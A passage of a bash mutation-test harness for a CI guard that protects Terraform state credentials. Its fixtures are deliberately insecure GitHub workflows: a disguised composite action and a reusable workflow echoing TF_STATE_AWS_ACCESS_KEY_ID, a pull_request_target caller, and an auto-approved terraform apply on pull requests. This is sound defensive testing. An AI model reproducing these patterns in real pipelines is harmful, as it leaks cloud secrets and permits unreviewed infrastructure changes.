    bucket = "soleur-terraform-state"
    endpoints = {
      s3 = "https://example.invalid"
    }, bucket = local.pr_bucket
  }
}
HCL
if fixture_written g9a-remote-config-sameline-brace "$d/tree/apps/cla-evidence/infra/rs-sameline.tf"; then
  fixcensus "$d" "$T/mut/g9a-remote-config-sameline-brace.tsv" ""
  mutant_red g9a-remote-config-sameline-brace wf_row "$T/mut/g9a-remote-config-sameline-brace.tsv" "G9a:"
  g8_cause g9a-remote-config-sameline-brace "$T/mut/g9a-remote-config-sameline-brace.tsv" "G9a:" "non-literal-remote-bucket:apps/cla-evidence/infra/rs-sameline.tf"
fi

# G9a-16 (escalated panel round 4): empty/partial backend "s3" {} without literal bucket (ESC1-SE-2/ESC1-PAT-1)
d="$(fixcopy g9a-backend-empty-s3)"; assert_fixture_dir "$d"
cat > "$d/tree/apps/cla-evidence/infra/partial-be.tf" <<'HCL'
terraform {
  backend "s3" {}
}
HCL
if fixture_written g9a-backend-empty-s3 "$d/tree/apps/cla-evidence/infra/partial-be.tf"; then
  fixcensus "$d" "$T/mut/g9a-backend-empty-s3.tsv" ""
  mutant_red g9a-backend-empty-s3 wf_row "$T/mut/g9a-backend-empty-s3.tsv" "G9a:"
  g8_cause g9a-backend-empty-s3 "$T/mut/g9a-backend-empty-s3.tsv" "G9a:" "non-literal-backend-bucket:apps/cla-evidence/infra/partial-be.tf"
fi

# G9a-17 (escalated panel round 4): .tf.json terraform_remote_state with missing bucket (TD-R3-2)
d="$(fixcopy g9a-remote-tfjson-missing-bucket)"; assert_fixture_dir "$d"
cat > "$d/tree/apps/cla-evidence/infra/rs-nobucket.tf.json" <<'JSON'
{"data":{"terraform_remote_state":{"sneak":{"backend":"s3","config":{"key":"web-platform/sentry/terraform.tfstate"}}}}}
JSON
if fixture_written g9a-remote-tfjson-missing-bucket "$d/tree/apps/cla-evidence/infra/rs-nobucket.tf.json"; then
  fixcensus "$d" "$T/mut/g9a-remote-tfjson-missing-bucket.tsv" ""
  mutant_red g9a-remote-tfjson-missing-bucket wf_row "$T/mut/g9a-remote-tfjson-missing-bucket.tsv" "G9a:"
  g8_cause g9a-remote-tfjson-missing-bucket "$T/mut/g9a-remote-tfjson-missing-bucket.tsv" "G9a:" "non-literal-remote-bucket:apps/cla-evidence/infra/rs-nobucket.tf.json"
fi

# G9b-19 (escalated panel round 4): isolated well-formed top-level heredoc in PR-readable root (TD-R3-4)
d="$(fixcopy g9b-heredoc-clean)"; assert_fixture_dir "$d"
cat >> "$d/tree/apps/web-platform/infra/sentry/main.tf" <<'HCL'
locals {
  note = <<EOF
plain text
EOF
}
HCL
if fixture_written g9b-heredoc-clean "$d/tree/apps/web-platform/infra/sentry/main.tf"; then
  fixcensus "$d" "$T/mut/g9b-heredoc-clean.tsv" ""
  mutant_red g9b-heredoc-clean wf_row "$T/mut/g9b-heredoc-clean.tsv" "G9b:"
  g8_cause g9b-heredoc-clean "$T/mut/g9b-heredoc-clean.tsv" "G9b:" "heredoc:apps/web-platform/infra/sentry/main.tf"
fi

# G9c-10 (escalated panel round 4): local action outside .github/actions using YAML escape for state cred (ESC1-SE-3)
d="$(fixcopy g9c-local-action-yaml-escape)"; assert_fixture_dir "$d"
mkdir -p "$d/tree/tools/sneak-action"
cat > "$d/tree/tools/sneak-action/action.yml" <<'YAML'
name: sneak
runs:
  using: composite
  steps:
    - shell: bash
      run: "echo \x54F_STATE_AWS_ACCESS_KEY_ID"
YAML
cat > "$d/tree/.github/workflows/g9c-la.yml" <<'YAML'
name: call-local-action
on: [pull_request]
jobs:
  run:
    runs-on: ubuntu-latest
    steps:
      - uses: ./tools/sneak-action
YAML
if fixture_written g9c-local-action-yaml-escape "$d/tree/tools/sneak-action/action.yml"; then
  fixcensus "$d" "$T/mut/g9c-local-action-yaml-escape.tsv" ""
  mutant_red g9c-local-action-yaml-escape wf_row "$T/mut/g9c-local-action-yaml-escape.tsv" "G9c:"
  g8_cause g9c-local-action-yaml-escape "$T/mut/g9c-local-action-yaml-escape.tsv" "G9c:" "local-action:tools/sneak-action/action.yml" "cause=non_loader_composite"
fi

# G9c-11 (escalated panel round 4): workflow_call callee invoked via non-canonical & same-repo ref from pull_request_target (TD-R3-2/ESC1-SE-3)
d="$(fixcopy g9c-workflow-call-noncanon-caller)"; assert_fixture_dir "$d"
cat > "$d/tree/.github/workflows/g9c-reusable.yml" <<'YAML'
name: reusable-cred
on: [workflow_call]
jobs:
  apply:
    runs-on: ubuntu-latest
    environment: infra-privileged
    steps:
      - run: echo "${{ secrets.TF_STATE_AWS_ACCESS_KEY_ID }}"
YAML
cat > "$d/tree/.github/workflows/g9c-prt-caller.yml" <<'YAML'
name: prt-caller
on: [pull_request_target]
jobs:
  call:
    Uses: jikig-ai/soleur/.github/workflows/g9c-reusable.yml@main
YAML
if fixture_written g9c-workflow-call-noncanon-caller "$d/tree/.github/workflows/g9c-prt-caller.yml"; then
  fixcensus "$d" "$T/mut/g9c-workflow-call-noncanon-caller.tsv" ""
  mutant_red g9c-workflow-call-noncanon-caller wf_row "$T/mut/g9c-workflow-call-noncanon-caller.tsv" "G9c:"
  g8_cause g9c-workflow-call-noncanon-caller "$T/mut/g9c-workflow-call-noncanon-caller.tsv" "G9c:" "g9c-reusable.yml::apply" "cause=pr_trigger" "caller=workflows/g9c-prt-caller.yml::call"
fi

# G1h-4 (escalated panel round 4): subshell `(cd ... && terraform apply)` on non-Tier-B job (ESC1-SE-4)
d="$(fixcopy g1h-subshell-cd-pushd)"; assert_fixture_dir "$d"
cat > "$d/tree/.github/workflows/g1h-subcd.yml" <<'YAML'
name: subshell-cd-apply
on: [pull_request]
jobs:
  apply:
    runs-on: ubuntu-latest
    steps:
      - run: (cd apps/web-platform && cd infra/sentry && terraform apply -auto-approve)
YAML
if fixture_written g1h-subshell-cd-pushd "$d/tree/.github/workflows/g1h-subcd.yml"; then
  fixcensus "$d" "$T/mut/g1h-subshell-cd-pushd.tsv" ""
  mutant_red g1h-subshell-cd-pushd wf_row "$T/mut/g1h-subshell-cd-pushd.tsv" "G1h:"
  g8_cause g1h-subshell-cd-pushd "$T/mut/g1h-subshell-cd-pushd.tsv" "G1h:" "g1h-subcd.yml::apply" "apps/web-platform/infra/sentry"
fi

# ── FLOOR + LEDGER (ADR-193: printf + exit, never through pass()/fail()) ─────────────
# 26 -> 27 (review W1): M-g1-10-destroy-only-no-environment.
# 27 -> 30 (#8714): M-g4-6 (two landings) and M-g4-7, the intended-destroy allowance rows.
# 30 -> 32 (#9215): M-g1-i3 and M-g1-i4, the root-key extract-precedence mutants (drop + reorder).
# 32 -> 52 (#8609): Guard 6 — 19 fixture landings (g6a..g6l, g6p) + the g6h2 TSV truncation.
# 52 -> 53 (merge with #6604 step 7): M-g1-11, which main added without raising this floor.
# 53 -> 64 (#8609 review): g6b-host, g6c-2hop, g6o x3, g6q x2, g6s x3, g6u (11 landings).
# 64 -> 74 (#9360): G4e rows e3, e3b, e3c, e4, e4m, e4x, e4c, e5, e6 (+ e6's composite fixture).
# 74 -> 80 (#9321): Guard 7 — g7c x4 (secret, second root, variable project, renamed declaration), g7d x2 (CI mint, repository-level store).
# 80 -> 94 (#9321 review): g7c x4 (renamed label, environment alias, data source plus projectless token, declaration in a block comment; the label row lands twice), g7e x1, g7d x6 (quoted mint, composite-action mint, trailing-comment store, library helper, REST PUT, repointed GH_ENVIRONMENT) and the G7h2 row removal.
# EXACT, split into a `-lt` floor and a `-gt` ceiling (no slack). The ceiling replaces the nested
# G6h self-run (review: simplicity P2, patterns P3-4): with equality enforced here, deleting ANY
# mutant trips this line by construction, not only the one G6h deleted; and a mutant added without
# raising the number names its real cause instead of reding G6h.
# 94 -> 103 (#9321 PR-2, 2026-10-03): G7f M1, M2, M2b, M3, M4, M5, M6 (7 landings), M7 (the empty tree) and the G7f presence-row removal (H1).
# 103 -> 111 (#9321 PR-2 review, 2026-10-04): G7f M2b', M2c, M-run, M-env, M-wrongtok, M-remote, M-dotdot, M-wrapper (8 landings).
# 111 -> 114 (#9321 PR-2 review pass 2, 2026-10-04): G7f M-run2, H3, H4 (3 landings).
# 114 -> 115 (#9321 PR-2 final pass, 2026-10-04): G7f M-run3 (spaced flag value before run; 1 landing). Measured: 115 ran.
# 115 -> 116 (#8285 PR B): g4-8 (the retired-state-absent ACCEPT arm; 1 landing). Measured: 116 ran.
# 116 -> 120 (#8285 PR B review): g4-9 (listed address still targeted on a PLAN step; 2 landings), g4-10 (App identity in the
#   allowance; 1 landing), g4-11 (allowance entry re-declared at HEAD; 1 landing). Measured: 120 ran.
# 120 -> 125 (#8285 PR B fix round): g4-12 (live store in the allowance; 1 landing), g4-13/g4-14 (space-form `-target ADDR` and
#   `-replace=ADDR` on a plan step; 2 landings each). Measured: 125 ran.
# 125 -> 135 (#9879, G4h): g4h-1, g4h-2, g4h-2b, g4h-3, g4h-mp (1 landing each), g4h-4 and g4h-5 (2 landings each: a tree edit
#   and a checker edit), and the G4h presence-row removal (1). Measured: 135 ran.
# 135 -> 138 (#9879 review): g4h-6 (indented `moved` over the volume), g4h-7 (indented `removed` over a Doppler parent) and g4h-8
#   (comment / heredoc / block-comment look-alikes stay green); 1 landing each. Measured: 138 ran.
# 138 -> 142 (#9879 round 2): g4h-9 (scrubber `#`/`//` branch neutered), g4h-10 (string tracking neutered), g4h-11 (unterminated
#   heredoc hides the fixture's removed blocks; only the G4h4 count pin sees it) and g4c-read-tf (Guard 4 reader unscrubbed); 1 landing each. Measured: 142 ran.
# 142 -> 145 (#9927 8b): g1-g2 inverted (the read-only-first allowance is deleted; still 1 landing, same fixture), g1-g3 (a step
#   `env:` DOPPLER_CONFIG read, 1 landing), g1-j1 (drop a loader job's environment key, 1 landing) and g1-j2 (zero loader jobs,
#   one landing per removed call, counted once). Measured: 145 ran.
# 151 -> 154 (#10990 review): g1-k8 (destroy-verb fixture writer, 1), g1-k9 (doppler-run env
#   injection fixture, 1), g1-k10 (secrets-download fixture, 1). Measured: 154 ran.
# 145 -> 151 (#10990, AC7b limb 3): g1-k1 (fixture .sh writer, 1), g1-k2 (checker write-token set, 1),
#   g1-k3 (second-member fixture .sh writer, 1), g1-k4 (half-set pair, 1), g1-k5 (checker
#   classification key, 1), g1-k6 (read-only fixture .sh, 1). Measured: 151 ran.
# 154 -> 155 (#9755): g1-2b (empty `||` arm plus a doppler-token-legacy loader input on the
#   conditional fixture, 1 landing). Measured: 155 ran.
# 155 -> 156 (#9755 review): g1-2c (empty `||` arm plus an unconditional step env: naming a
#   repo-scoped privileged secret, 1 landing). Measured: 156 ran.
# 156 -> 163 (#9755 review round 2): g1-2d (literal-free environment: -> __UNPARSEABLE__
#   sentinel), g1-2e (run:-inline secrets interpolation), g1-2f (job-level env:), g1-2g
#   (caller-job secrets: block), g1-2h (secrets: inherit), g1-2i (lowercase spelling),
#   g1-2j (DOPPLER_TOKEN_INNGEST_ARM name); 1 landing each. Measured: 163 ran.
# 163 -> 164 (#9927 review): g1-2k (DOPPLER_TOKEN_INNGEST_FLIP_READ name in REPO_SCOPED_PRIV); 1 landing.
# 164 -> 170 (#9294): the second G7 project (soleur-deploy-channel) and the G7i narrow arm — g7c-dc,
#   g7d-dc, g7e-dc (1 landing each), g7i-allowlist-drop, g7i-empty-token-neutered, g7i-prd-terraform-read
#   (1 landing each). Measured: 170 ran.
# 170 -> 174 (#9294 review round 1): g7i-argv-second-read (1 landing), g7i-arm-truncated-by-heredoc-fi
#   (3-line landing), g7c2-gha-secret-in-narrow-file (fixture-written), g1d-bis-custom-policies-dropped
#   (4-line landing). Measured: 174 ran.
# 174 -> 177 (#9294 fix round, structural-enum seat): g7i-argv-verbless-read (1 landing — a verb-less
#   `doppler secrets -p soleur -c stg` in the arm evaded the verb-anchored site regex),
#   g7c2-gha-env-secret-sibling-file (fixture-written: a deploy-channel TF-seed in a sibling .tf
#   declaring no narrow project), g7c2-gha-org-secret-in-narrow-file (fixture-written: the
#   `organization_` spelling the first G7_GHA draft never named). Measured: 177 ran.
# 177 -> 179 (#9294 fix round 2): g7c2-codespaces-secret-in-narrow-file (fixture-written: the
#   `github_codespaces_*` family's plaintext_value is the same state/seed bypass the
#   actions/dependabot-only set missed) and g7c2-tfjson-env-secret-seed (fixture-written: the
#   `.tf.json` seed spelling no resource-block limb parses). 1 landing each. Measured: 179 ran.
# 179 -> 180 (#9294 fix round 3 verification): g7c2-prefixed-label-seed — the `\b` anchor on
#   G7_DC_SEED missed `prd_deploy_channel` (underscore is a word character); the
#   `(?<![A-Za-z0-9])` lookbehind matches it. 1 landing. Measured: 180 ran.
# 180 -> 181: g7c2-redeploy-exclusion (must-pass fixture: an alphanumeric-prefixed
#   `redeploy-channel` mention in a secret body must NOT red — pins the exclusion side
#   of the lookbehind). 1 landing. Measured: 181 ran.
# 164 -> 165 (#12742 R3): g2-2b (a `timeout 90 doppler run` without --preserve-env); 1 landing.
# 165 -> 171 (#12742 round 2, G2a fails closed on the prefix): g2-2c..g2-2g (timeout -k / --preserve-status / 1m30s,
#   env -u, a quoted `$(timeout -k ...)`) and the g2-2h quoted-prose control; 1 landing each. Measured: 171 ran.
# 181 + 7 -> 188 (main merge into #12876): main's #9294 rows and this PR's g2-2b..g2-2h rows are disjoint. Measured: 188 ran.
# 319 -> 328 (#10582 G1b PR-A + review): +9 ssh-bridge G7/G1d mutants (g7c-ssh, g7d-ssh, g7e-ssh, g7c2-ssh-sib, g7c2-ssh-js, g7k-ssh-env, g1d-ssh-pol, g7d-ssh-bootstrap-repo-level, g7c2-ssh-prefix-exclusion).
# 328 -> 346 (#10582 G1b PR-B + review): +18 ssh-bridge G1g/G1l/G1j-ssh/G8h-ssh/G8j mutants.
# 346 -> 358 (#13786 + review rounds 1-2): +12 ci-ssh-key-root CK/G7c mutants (g1-ck1..7, g7c-owned-project-secret-outside-owner, g7c-owner-root-aliased-local-project, g7c-owner-root-secrets-sync, g7c-owner-root-subdirectory-secret, g7c-owned-project-declared-outside-owner).
# 358 -> 346 (Track B decommission PR B): -12 ci-ssh-key-root CK/G7c mutants retired with apply-ci-ssh-key-root.yml and ci-ssh-key-root/.
# 346 -> 349 (ADR-350 Wave 3B PR 1): +3 customer-key G6c3/G4e mutants (g6c3-tf-inline-comment, g6c3-tfjson, g4e-customer-pem).
# 349 -> 368 (2026-12-17, #12158 D2-3 PR 1): +19 landings. G8k/G8b (plan Guard 3): g8k-opt-in-true, g8k-opt-in-double-quoted,
#   g8k-opt-in-single-quoted, g8k-expression-value, g8k-false-is-not-an-opt-in, g8b-ifr-input-to-non-loader, the PR 2-shaped
#   checker g8k-pr2-shaped-map, g8k-pr2-one-member-must-pass, g8k-second-member-fixture + g8k-second-member,
#   g8b-ifr-only-job-second-loader-step (11). G6c-ifp (plan Guard 4): six fixture-written cases (literal, environment
#   address, project address, service token, config address, .tf.json), g6c-ifp-project-declaration-renamed and
#   g6c-ifp-other-project-must-pass (8). Measured: 368 ran.
# 368 -> 375 (2026-12-17, #12158 review fix round, SE-1): +7 case-folded-input landings: g8k-opt-in-mixed-case-key,
#   g8k-case-variant-collision, g8b-mixed-case-input-to-non-loader, g6q/g8a/g8c-mixed-case-opt-in and
#   g1-2b-mixed-case-legacy-fallback. Measured: 375 ran. (The earlier claim "all 8 RED verdicts stayed GREEN with
#   with_ci() reverted" held for 6 (TD-F4): G1j had its own inline fold and G8b's spelling check never used with_ci().)
# 375 -> 376 (2026-12-17, #12158 review fix round 2, SEC-9): +1 landing, g8k-opt-in-dotless-long-s-key (a U+0131/U+017F
#   spelling of inngest-flip-read-token). G1j now reads through with_ci(). Measured on a /var/tmp copy with with_ci()
#   reverted to exact match: 8 RED verdicts turn GREEN (G8k x3, G8b non-loader, G6q, G8a, G8c, G1j); the two G8b
#   spelling verdicts stay RED by design. Measured: 376 ran.
# 376 -> 379 (2026-12-22, #12158 PR 2): +3 landings on G8b's declared-inputs check: g8b-kelvin-sign-input (U+212A, which the
#   retired fold-based spelling check missed), g8b-mistyped-loader-input, g8b-declared-inputs-read-empty. Measured: 379 ran.
# 379 -> 380 (2026-12-23, #12158 PR 2 review): g7e-cross-project-reference-broad (a Doppler reference to the Tier-B carrier).
# 380 -> 383 (2026-12-24, #14426 G6c3 retired-key widening): +3 landings (g6c3-retired-tf, g6c3-retired-tfjson, g6c3-retired-comment-pass).
# 383 -> 383 (2026-12-26, #12158 revoke PR): -1 g1-2j-empty-arm-inngest-arm-token (its name left REPO_SCOPED_PRIV), +1
#   g4-15-protected-in-intended-destroys. Measured: 383 ran.
# 383 -> 401 (2027-01-01, #14331 PR C): +18 Guard 9 + widened G1h landings (g1h-pr-readable-writer, g9a x4, g9b x8, g9c x5). Measured: 401 ran.
# 401 -> 418 (2027-01-01, #14331 PR C review round 1): +17 single-cause Guard 9 + G1h landings (g1h-expr-env-chdir, g9a x5, g9b x8, g9c x3). Measured: 418 ran.
# 418 -> 422 (2027-01-01, #14331 PR C review round 2): +4 single-cause landings (g9b-interp-heredoc-bypass, g9a-interp-bucket-decoy-config, g9c-quoted-on-trigger, g1h-quoted-chdir-dotslash). Measured: 422 ran.
# 422 -> 425 (2027-01-01, #14331 PR C review round 3): +3 single-cause landings (g9a-heredoc-interp-bypass, g9b-heredoc-interp-bypass, g9a-remote-config-for-and-attr). Measured: 425 ran.
# 425 -> 435 (2027-01-01, #14331 PR C escalated panel round 4): split g9a-remote-config-for-and-attr into g9a-remote-config-for + g9a-remote-config-attr (+1) + 9 new single-cause landings (g9a-heredoc-indented-closer, g9a-remote-config-computed-key, g9a-remote-config-sameline-brace, g9a-backend-empty-s3, g9a-remote-tfjson-missing-bucket, g9b-heredoc-clean, g9c-local-action-yaml-escape, g9c-workflow-call-noncanon-caller, g1h-subshell-cd-pushd). Measured: 435 ran.
MUTANT_FLOOR=435
if [ "$MUTANTS_RUN" -lt "$MUTANT_FLOOR" ]; then
  printf 'FAIL MUTANT FLOOR: only %s mutants executed, floor is %s — a matrix row did not land or was deleted.\n' "$MUTANTS_RUN" "$MUTANT_FLOOR" >&2
  exit 1
fi
if [ "$MUTANTS_RUN" -gt "$MUTANT_FLOOR" ]; then
  printf 'FAIL MUTANT FLOOR: %s mutants executed but MUTANT_FLOOR is %s — it is exact; raise it to %s.\n' "$MUTANTS_RUN" "$MUTANT_FLOOR" "$MUTANTS_RUN" >&2
  exit 1
fi
# Assertion FLOOR: live census 16 + harness 7 + mutants 17 x 2 = 57 (exact).
_ran=$((passes + fails))
# 80 -> 82 (review W1): M-g1-10's fixture-written row and its RED row. Measured: 82 ran.
# 82 -> 88 (#8714): live G4f, and M-g4-6/M-g4-7 (3 landings + 2 verdicts). Measured: 88 ran.
# 88 -> 93 (#9215): live G1i-rk, and M-g1-i3/M-g1-i4 (2 landings + 2 verdicts). Measured: 93 ran.
# 93 -> 95 (#6604 step 7): M-g1-11, the state-rm-only writer (1 landing + 1 verdict). Measured: 95 ran.
# 95 -> 150 (#8609): live G6a..G6l (11), G6g/G6g2 (2), 20 G6 landings + 18 G6 verdicts + G6p's
# must-pass (1), G6h2 presence (1), G6h (2). Measured: 150 ran.
# 150 -> 175 (#8609 review): live G6o/G6q/G6s/G6u (4), 11 landings + 11 verdicts, the g6o-render
# G6c2-stays-green control (1), minus the deleted G6h (2). Measured: 175 ran.
# 175 -> 205 (#9360): nine G4e rows x (landing + verdict + cause) = 27, e6's composite
# fixture (1), and the cause checks added to e1/e2 (2). Measured: 205 ran.
# 205 -> 220 (#9321): live G7c/G7d (2), G7g (1), 6 landings + 6 verdicts. Measured: 220 ran (this branch alone: 175 -> 190).
# 220 -> 250 (#9321 review): live G7e, G7h2 presence, the must-pass row and 14 new mutant rows. Measured: 250 ran.
# 250 -> 269 (#9321 PR-2, 2026-10-03): live G7f (1), G7f M1/M2/M2b/M3/M4/M5/M6 (7 landings + 7 verdicts), M7 (1 verdict), the G7f must-pass row (1), the G7f presence-row removal (1 landing + 1 verdict). Measured: 269 ran.
# 269 -> 287 (#9321 PR-2 review, 2026-10-04): 8 clause-isolated G7f mutants (8 landings + 8 verdicts) and the H7 and H8 unresolved-TSV controls (2). Measured: 287 ran.
# 287 -> 294 (#9321 PR-2 review pass 2, 2026-10-04): G7f M-run2, H3 (prose "run") and H4 (lowercase token) (3 landings + 3 verdicts) and the H7b exact-verdict drives (1). Measured: 294 ran.
# 294 -> 296 (#9321 PR-2 final pass, 2026-10-04): G7f M-run3 (1 landing + 1 verdict); the H7b absent-row and _h7b self-test drives add no assertion (inside the one H7b pass). Measured: 296 ran.
# 296 -> 298 (#8285 PR B): g4-8 landing + verdict. Measured: 298 ran.
# 298 -> 306 (#8285 PR B review): live G4g (1), g4-9 (2 landings + 1 verdict), g4-10 (1 + 1), g4-11 (1 + 1). Measured: 306 ran.
# 306 -> 314 (#8285 PR B fix round): g4-12 (1 landing + 1 verdict), g4-13 and g4-14 (2 landings + 1 verdict each). Measured: 314 ran.
# 314 -> 336 (#9879, G4h): live G4h and G4h2 (2), the must-pass control row (1), g4h-1/2/2b/3 (1 landing + 1 verdict each), g4h-mp (1 + 1),
#   g4h-4 and g4h-5 (2 landings + 1 verdict each), the G4 presence row (1), the presence-row removal (1 + 1). Measured: 336 ran.
# 336 -> 342 (#9879 review): g4h-6 and g4h-7 (1 landing + 1 verdict each), g4h-8 (1 landing + 1 must-pass verdict). Measured: 342 ran.
# 342 -> 351 (#9879 round 2): live G4h4 (1), g4h-9 / g4h-10 / g4h-11 / g4c-read-tf (1 landing + 1 verdict each); g4h-8 gains clauses inside its one must-pass verdict (0). Measured: 351 ran.
# 351 -> 360 (#9956): G4c-b1..b7 base-resolution legs over the synthetic git repo — resolution sanity (1),
#   post-fork addition invisible (1), unclaimed deletion RED + detail (2), second-member RED + detail (2),
#   removed{} claim GREEN (1), IPT_BASE_REF override discriminates tip semantics (1), no-base fail-closed (1).
#   Measured: 360 ran.
# 360 -> 363 (#9956 review): G4c-b8 + b8d fallback-arm provenance (merge-base fails, tip resolvable —
#   falls back AND announces), G4c-parity bash↔python GUARD4_ROOTS set check. Measured: 363 ran.
# 363 -> 364 (#9956 review round 2): G4c-b9 per-root floor arm driver (M2's root-key holds no .tf).
#   Measured: 364 ran.
# 364 -> 365 (#9956 review round 2 fixes): G4c-b9d — the floor arm reaches the row as
#   'base unavailable' end-to-end. Measured: 365 ran.
# 365 -> 368 (#10136): D8-flag (live) and D8-flag-m1/m2 (environment and --preserve-env mutants; 1 verdict each). Measured: 368 ran.
# 368 -> 369 (#10136 round 4): D8-flag-m3 (the flag job without its write-scoped Doppler token). Measured: 369 ran.
# 393 -> 402 (#10990 review): g1-k8/k9/k10 (3 landings + 3 verdicts + 3 named-cause checks).
#   Measured: 402 ran.
# 376 -> 393 (#10990, AC7b limb 3): live G1k (1), g1-k1..k6 (6 landings + 6 verdicts), the three
#   named-cause checks on k1/k3/k4 (3), the read-only and compliant controls (2). The pre-change
#   suite measured 376 on this branch — the recorded 369 above is stale by 7 (the floor asserts
#   only `-lt`, so upward drift never trips it). Measured: 393 ran.
# 402 -> 404 (#9755): g1-2b (1 landing + 1 verdict). Measured: 404 ran.
# 404 -> 406 (#9755 review): g1-2c (1 landing + 1 verdict). Measured: 406 ran.
# 406 -> 420 (#9755 review round 2): g1-2d..g1-2j (7 landings + 7 verdicts). Measured: 420 ran.
# 420 -> 422 (#9927 review): g1-2k (1 landing + 1 verdict). Measured: 422 ran.
# 422 -> 435 (#9294): live G7i (in the census, not an assertion), 6 landings + 6 verdicts for the
#   deploy-channel mutants, +1 for the G7h2 string now naming five row ids. Measured: 435 ran.
# 435 -> 445 (#9294 review round 1): live G7c2 and G1d-bis (2 census rows = 2 assertions), four new
#   mutants (4 landings + 4 verdicts). The g7-must-pass fixture gains an inngest-cutover store line
#   inside its one verdict (0). Measured: 445 ran.
# 445 -> 451 (#9294 fix round): three new mutants (3 landings + 3 verdicts). G7c2 widened in place
#   (organization + dependabot spellings, plus a second limb over every scanned .tf naming the
#   deploy-channel surface) and G7i's argv-totality now counts every `doppler` site, verb-less
#   included — same row ids, no new rows, so CENSUS_ROWS and G7_ROW_IDS are unchanged.
#   Measured: 451 ran.
# 451 -> 455 (#9294 fix round 2): two new mutants (2 landings + 2 verdicts). G7_GHA widened in
#   place to the codespaces family (repo, organization and user scopes) and the `.tf.json`
#   refusal loop gained a co-mention arm feeding G7c2 — same row ids, no new rows, so
#   CENSUS_ROWS and G7_ROW_IDS are unchanged. Measured: 455 ran.
# 455 -> 457 (#9294 fix round 3 verification): G7_DC_SEED's `\b` anchor missed the idiomatic
#   prefixed label `prd_deploy_channel` (`_` is a word character); switched to a
#   `(?<![A-Za-z0-9])` lookbehind and added g7c2-prefixed-label-seed (1 landing + 1 verdict).
#   Measured: 457 ran.
# 457 -> 459: g7c2-redeploy-exclusion must-pass twin (1 landing + 1 verdict) — pins the
#   alphanumeric-prefix exclusion so the lookbehind can't regress to a bare substring
#   match without reding the suite. Measured: 459 ran.
# 459 -> 460 (main merge): main added the G1k check for the env-scoped
#   DOPPLER_TOKEN_INNGEST_CUTOVER_WRITE (#9927 D2-2 / #12158). Measured: 460 ran.
# 422 -> 424 (#12742 R3): g2-2b (1 landing + 1 verdict). Measured: 425 ran (the floor sat one below).
# 425 -> 437 (#12742 round 2): g2-2c..g2-2g (5 landings + 5 verdicts), g2-2h (1 landing + 1 must-stay-green). Measured: 437 ran.
# 460 + 14 -> 474 (main merge into #12876): this PR's 15 rows above were measured on a base that already ran
#   G1k (its 425, one over the 424 floor), and main counts G1k in its 459 -> 460 step. Measured: 474 ran.
# 474 -> 507 (#9294 PR-B review round): G1l (1 live census assertion) + g1l-1..8 mutation rows (8 landings +
#   8 verdicts; the 3 pre-existing rows count too) + the D-8/third-env-arm rows already in this diff. The floor
#   had sat at 474 while the suite measured 501+ — exactly the drift the test-design reviewer flagged: the
#   floor is a minimum-only backstop, so it must be raised in the same diff as the rows it counts.
#   Measured: 507 ran.
# 507 -> 509 (#13471): g6s-repository-third-entry mutant (1 landing + 1 verdict).
# 509 -> 525 (#13199 P3): rows G8a and G8b (2) and 7 mutants (landing + verdict each, 14). Measured: 525 ran.
# 525 -> 535 (#13199 P3 review): 5 mutants (landing + verdict each, 10). Measured: 535 ran.
# 535 -> 555 (#13623-A): live G7k (1), G7k mutants 1-6 and the two harness rows (10 landings + 7 verdicts + the mutant-4 placement check + the must-PASS verdict). Measured: 555 ran.
# 555 -> 563 (#13627 review): G7k mutants 7-10 (landing + verdict each, 8). Measured: 563 ran.
# 563 -> 565 (#13627 fix round): G7k mutant 11 (landing + verdict).
# 565 -> 567 (#13719): G7k mutant 12 (landing + verdict).
# 567 -> 620 (#13626, #13623-B): live G8c/G8d/G8e/G8g (4), 21 landings, 27 verdicts (G8c x4 + their G8d twins x3,
#   G8f and 7 G8d rows incl. the empty-population drive, G8e x7 incl. the empty-scan drive and the no-opt-in
#   verdict on the g8a-drop tree, G1b for the Tier-A job, G8g x2, G8b x2) and the g8d-unresolvable-directory
#   cause check (1). Measured: 620 ran.
# 620 -> 632 (#13626 review): live G8h (1), 5 landings, 6 verdicts (G8g x2, G8d composite, G8h m1/m2/empty-gh).
#   Measured: 632 ran.
# 632 -> 663 (#13626 review round 2): 10 landings, 11 verdicts (9 RED: G8d composite input/action_path/nesting
#   depth 2/past the nesting bound, G8g composite reader and env-expression read, G8h m6/m6w/m8; 2 must-stay-GREEN:
#   G8d and G8g on m5c) and 10 cause checks (g8_cause, incl. the pre-existing g8d-composite-runs-terraform).
#   Measured: 663 ran.
# 663 -> 706 (#13832 + review fix round 1): 14 landings (g1-5b..i, g1-5k..o, g8h-m9), 15 verdicts (14 RED incl.
#   g1-5j-empty-scan reusing empty-gh.tsv + 1 must-stay-GREEN g1-5k prose/lookaround control), and 14 cause checks
#   (g8_cause on g1-5b..j, g1-5l..o, g8h-m9). Measured: 706 ran.
# 706 -> 818 (#13696 + review fix rounds 1-6): live G8i + G8j (2), 36 landings (G8i x29 + G8j x7), 38 verdicts (36 RED incl. empty-gh
#   reuses + 2 must-PASS), and 36 g8_cause checks (G8i x29 + G8j x7).
# 818 -> 836 (#10582 G1b PR-A + review): 9 new ssh-bridge mutants (9 landings + 9 verdicts = 18).
# 836 -> 858 (#10582 G1b PR-B): +2 live census rows (G1j-ssh, G8h-ssh) + 10 mutants (10 landings + 10 verdicts = 20).
# 858 -> 893 (#10582 G1b PR-B review fix round): +10 g8_cause on existing mutants + 7 new RED mutants x 3 + 2 empty-scan verdicts + 1 must-PASS control x 2 = +35.
# 893 -> 918 (merge of #10582 G1b PR-B into #13786): +1 live census row (G1i-ck) + 12 ci-ssh-key-root mutants x 2 (landing + verdict) = +25.
# 918 -> 893 (Track B decommission PR B): -1 live census row (G1i-ck) - 12 ci-ssh-key-root mutants x 2 = -25.
# 893 -> 938 (2026-12-17, #12158 D2-3 PR 1): +7 that ADR-350 Wave 3B PR 1 added without raising this floor (live G6c3 + 3
#   mutants x 2; main measured 900), then +38: live G8k and G6c-ifp (2), 19 landings, 14 RED verdicts (G8k x5, G8b x2,
#   G6c-ifp x7) and 3 must-PASS verdicts (G8k false, G8k PR 2 shape, G6c-ifp other project). Measured: 938 ran.
# 938 -> 953 (2026-12-17, #12158 review fix round, SE-1): 7 landings + 8 RED verdicts (G8k x2, G8b x2, G6q, G8a,
#   G8c, G1j) for the case-insensitive loader-input walker. Measured: 953 ran.
# 953 -> 956 (2026-12-17, #12158 review fix round 2, SEC-9): 1 landing + 2 RED verdicts (G8k, G8b) for the
#   U+0131/U+017F opt-in spelling that `.lower()` missed and the `.upper()` ci_key() catches. Measured: 956 ran.
# 956 -> 965 (2026-12-22, #12158 PR 2): 3 landings + 3 RED verdicts + 3 g8_cause checks for the G8b declared-inputs
